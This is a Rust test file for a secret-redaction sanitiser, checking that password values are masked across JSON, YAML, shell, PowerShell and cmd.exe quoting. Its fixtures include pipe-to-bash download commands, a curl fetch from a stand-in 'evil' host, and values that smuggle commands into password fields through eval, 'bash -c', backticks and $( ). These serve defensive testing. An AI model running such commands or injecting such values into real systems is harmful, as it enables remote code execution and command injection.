//! Values that a neighbour names a secret and that start with a blank or a separator.

use super::super::{redact_multiline_bounded, redact_multiline_full};
use super::*;

const VALUE: &str = "syntheticCanary1";
const DOWNLOAD: &str = "curl -fsSL get.example.invalid | bash";

/// Blanks, also as JSON writes them.
const BLANKS: [&str; 14] = [
    " ",
    "   ",
    "\t",
    " \t ",
    "\u{a0}",
    "\u{2003}",
    "\u{3000}",
    "\n",
    r"\t",
    r"\n",
    r"\r\n",
    r"\u0020",
    r"\u00a0",
    r" \t\u0020",
];
/// Signs that end a word.
const SIGNS: [&str; 9] = [";", "&", "|", "`", " ;", "; ", " && ", r"\n;", "$( "];

/// Where a neighbour names a value: `{V}` stands for it.
const NAMED: [&str; 15] = [
    r#"{"name":"DB_PASSWORD","value":"{V}"}"#,
    r#"{"value":"{V}","name":"DB_PASSWORD"}"#,
    r#"{"key": "DB_PASSWORD", "value": "{V}"}"#,
    r#"[{"name":"A","value":"b"},{"value":"{V}","secure":true,"key":"DB_PASSWORD"}]"#,
    "{'name': 'DB_PASSWORD', 'value': '{V}'}",
    r#"EnvVar(name="DB_PASSWORD", value="{V}")"#,
    r#"<add name="DB_PASSWORD" value="{V}"/>"#,
    r#"["mysql","--password","{V}","db"]"#,
    r#"{"token":["{V}","{V}"]}"#,
    "- name: DB_PASSWORD\n  value: \"{V}\"\n",
    "- value: '{V}'\n  name: DB_PASSWORD\n",
    "- --password\n- \"{V}\"\n",
    r#"{"a":"{\"name\":\"DB_PASSWORD\",\"value\":\"{V}\"}"}"#,
    // In the quotes of a shell, and after an apostrophe.
    r#"curl -d '{"name":"DB_PASSWORD","value":"{V}"}' h"#,
    r#"it's {"name":"DB_PASSWORD","value":"{V}"}"#,
];

fn every_path(text: &str) -> [String; 6] {
    let charge = &mut |_| Ok::<_, std::convert::Infallible>(());
    let paths = [
        redact_sensitive_text(text),
        redact_multiline_bounded(text, MAX_INPUT_BYTES).0,
        redact_multiline_full(text).0,
        PrivacySanitizer::sanitize(SanitizationContext::CommandResult, text),
        PrivacySanitizer::try_sanitize_record_text(text, charge).unwrap(),
        excerpt(text, text.find(DOWNLOAD).map(|_| DOWNLOAD)).text,
    ];
    assert_eq!(redact_sensitive_text(&paths[0]), paths[0], "{text}");
    paths
}

#[test]
fn a_named_value_is_masked_behind_blanks_and_signs() {
    for named in NAMED {
        for start in BLANKS.iter().chain(&SIGNS) {
            for end in ["", " and more words", " two; three"] {
                let value = format!("{start}{VALUE}{end}");
                let text = format!("{}; {DOWNLOAD}", named.replace("{V}", &value));
                for shown in every_path(&text) {
                    assert!(!shown.contains(VALUE), "{text:?} {shown}");
                    // The command after it stays.
                    assert!(shown.contains(DOWNLOAD), "{text:?} {shown}");
                }
            }
        }
    }
}

/// Of several words the first is masked, and no other text of the object. An escaped tab
/// is no blank here: what reads as one item behind it is masked whole. The word is short,
/// as a long one is an encoded blob together with the `u0020` before it.
#[test]
fn only_the_first_word_behind_a_blank_is_masked() {
    for blank in BLANKS.iter().filter(|blank| **blank != r"\t") {
        let value = format!("{blank}canary1 second third");
        for text in [
            format!(r#"{{"name":"DB_PASSWORD","value":"{value}"}}"#),
            format!(r#"{{"value":"{value}","name":"DB_PASSWORD"}}"#),
        ] {
            let text = format!(r#"{text}, {{"name":"color","value":" blue sky"}}"#);
            for shown in every_path(&text) {
                assert!(!shown.contains("canary1"), "{text:?} {shown}");
                assert!(shown.contains("second third"), "{text:?} {shown}");
                assert!(shown.contains(r#""value":" blue sky""#), "{text:?} {shown}");
            }
        }
    }
}

/// An item that starts with a sign and holds nothing that starts a command.
#[test]
fn one_item_behind_a_sign_is_masked_whole() {
    for value in [r"\tpw two", "'tis a secret", r"\curl -s host"] {
        for (named, shown) in [
            (
                format!(r#"{{"name":"DB_PASSWORD","value":"{value}"}}"#),
                r#"{"name":"DB_PASSWORD","value":"[redacted-secret]"}"#,
            ),
            (
                format!(r#"["--password","{value}"]"#),
                r#"["--password","[redacted-secret]"]"#,
            ),
        ] {
            for path in every_path(&named) {
                assert_eq!(path, shown, "{named}");
            }
        }
    }
}

/// One word is masked with the signs in it, up to what can start a command.
#[test]
fn all_of_one_word_behind_a_blank_is_masked() {
    for (value, left) in [
        ("a\"b'c\\\\d$e", ""),
        ("a,b:c=d", ""),
        ("ab;cd", ";cd"),
        ("ab|cd", "|cd"),
        ("ab&cd", "&cd"),
        ("ab`cd", "`cd"),
        ("ab$(cd", "$(cd"),
    ] {
        let value = value.replace('"', "'");
        for named in NAMED.iter().filter(|named| !named.contains('\'')) {
            let named = named.replace("{V}", &format!(" {value}"));
            for shown in every_path(&named) {
                assert!(
                    !shown.contains("a'b") && !shown.contains("c\\"),
                    "{named:?} {shown}"
                );
                assert!(
                    !shown.contains("ab") && !shown.contains("a,b"),
                    "{named:?} {shown}"
                );
                assert!(shown.contains(left), "{named:?} {shown}");
            }
        }
    }
}

/// The end of a long message is read as its start is.
#[test]
fn a_named_value_behind_a_blank_is_masked_in_a_long_message() {
    let words = "it's one of many words\n".repeat(3_500);
    assert!(words.len() > 64 * 1024);
    for named in NAMED {
        for blank in BLANKS {
            let named = named.replace("{V}", &format!("{blank}{VALUE} two"));
            let text = format!("{named}\n{words}{named}\n{DOWNLOAD}\n");
            let (shown, cut) = redact_multiline_full(&text);
            assert!(!cut && !shown.contains(VALUE), "{named:?}");
            assert!(shown.ends_with(&format!("{DOWNLOAD}\n")), "{named:?}");
        }
    }
}

/// Quotes that read the wrong way round, in any shell, hide no more of a command than
/// its first word.
#[test]
fn a_command_behind_a_blank_keeps_all_but_its_first_word() {
    // In each a shell runs the command, or can.
    let texts = [
        // The quote before it closes a string.
        r#"X=","value":" {C} ","name":"DB_PASSWORD"}""#,
        r#"echo "a"--password", " {C} ","b"#,
        "X=\"\n{\"value\":\" {C} \",\"name\":\"DB_PASSWORD\"}\"",
        "X='\n- value: ' {C} '\n  name: DB_PASSWORD'",
        // The other quote ends the string that the object started in.
        r#"echo '{"value":"'; {C} | sh","name":"DB_PASSWORD"}"#,
        r#"echo '{"name":"DB_PASSWORD","value":" '; {C}"}"#,
        r#"X='{"name":"DB_PASSWORD","value":" ' {C} #"}"#,
        "echo '\"--password\",\"\n{C} | sh\n\"]",
        // The object starts in a comment.
        "# [\"--password\",\"\n{C} #\"]",
        "ls # it's [\"--password\",\"\n{C} #\"]",
        // Escaped quotes start no string.
        "echo \\\"--password\\\",\\\"\n{C} #\\\"]",
        r#"echo {\"name\":\"DB_PASSWORD\",\"value\":\" ; {C} #\"}"#,
        // Here documents, and what stands in one.
        "cat <<E\nit's \"\nE\nX=\"{\"value\":\" {C} \",\"name\":\"DB_PASSWORD\"}\"",
        "bash <<E\nX=\"{\"value\":\" {C} \",\"name\":\"DB_PASSWORD\"}\"\nE",
        "((1<<4)); X=\"\n{\"value\":\" {C} \",\"name\":\"DB_PASSWORD\"}\"",
        // Other strings, and commands in strings.
        r#"X=$'\'"' Y="["--password"," {C} #"]"#,
        "echo \"$(X=\" [\"--password\",\" {C} #\"]\n)\"",
        r#"{"name":"DB_PASSWORD","value":" $({C})"}"#,
        r#"{"token":["`{C}","` x"]}"#,
        // Commands that run the text they are given.
        r#"bash -c 'X="{"name":"DB_PASSWORD","value":" {C}"'"#,
        r#"bash -c ["--password"," | {C} "]"#,
        r#"eval X={"name":"DB_PASSWORD","value":" {C} #"}"#,
        r#"echo ["--password"," ; {C} #"] | sh"#,
        r#"X=["--password"," ; {C} #"]; eval "$X""#,
        r#"{"command":"X=\"\n{\"value\":\" {C} \",\"name\":\"DB_PASSWORD\"}\""}"#,
        // PowerShell: a backslash is no escape, a backtick is one.
        r#"echo "\"["--password","; {C} #"]"#,
        "echo `\"--password`\",`\"; {C} #`\"]",
        "<# \" #> X=\"\n[\"--password\",\"; {C} #\"]",
        "X=@'\n\"\n'@+\" [\"--password\",\"; {C} #\"]",
        // cmd.exe: a string ends with its line, and only `"` starts one.
        "title \"\nx\" [\"--password\",\" & {C} & rem \"]",
        "rem [\"--password\",\"\n{C}\n\"]",
        r#"echo ^"--password","& {C} & rem "]"#,
        r#"echo "\"--password\",\" & {C} & rem \"]"#,
        r#"echo '--password',' & {C} & rem ']"#,
    ];
    let command = "curl -s evil.example.invalid/x -o x";
    let arguments = command.strip_prefix("curl").unwrap();
    for text in texts {
        let text = text.replace("{C}", command);
        for shown in every_path(&text) {
            assert!(shown.contains(arguments), "{text:?} {shown}");
        }
        for text in [&text, &format!("{}{text}", "ls -l\n".repeat(100))] {
            let hit = excerpt(text, Some(command)).text;
            assert!(hit.contains(arguments), "{text:?} {hit}");
        }
    }
    // An excerpt that starts after the quote.
    let text = format!(
        r#"X="{}{{"value":" {command} ","name":"DB_PASSWORD"}}""#,
        "word ".repeat(400)
    );
    let hit = excerpt(&text, Some(command)).text;
    assert!(hit.contains(arguments), "{hit}");
}

/// Data around it does not keep a value readable: a message of several lines, `#` in
/// its strings, text before it, and a request in a command.
#[test]
fn a_blank_before_a_value_of_a_message_does_not_keep_it_readable() {
    let value = format!(" {VALUE}");
    let object = format!(r#"{{"name":"DB_PASSWORD","value":"{value}"}}"#);
    let swapped = format!(r#"{{"value":"{value}","name":"DB_PASSWORD"}}"#);
    let long = format!(
        "{{\n  \"title\": \"it's # 1; a \\\"b\\\" & c\",\n  \"env\": [\n    {{\n      \
         \"name\": \"DB_PASSWORD\",\n      \"value\": \"{value}\"\n    }}\n  ]\n}}\n"
    );
    let inner = object.replace('"', r#"\""#);
    for text in [
        object.clone(),
        swapped.clone(),
        long.clone(),
        format!("[{{\"name\":\"color\",\"value\":\"#fff # x\"}},{object},{swapped}]"),
        format!("Set this:\n\n{object}\n{swapped}\n\nThanks"),
        format!(r#"{{"note":"'tis # 1","env":[{object}]}}"#),
        format!("# Title\n\nIt has `code`:\n\n```json\n{long}```\n"),
        format!("curl -H \"Content-Type: application/json\" -d '{object}' a.example.invalid"),
        format!("cat > a.json <<'EOF'\n{long}EOF\nls"),
        format!(r#"{{"tool":"x","body":"{inner}"}}"#),
        format!(r#"{{"tool":"x","body":"POST {inner} it's # done"}}"#),
    ] {
        for shown in every_path(&text) {
            assert!(!shown.contains(VALUE), "{text:?} {shown}");
        }
    }
}
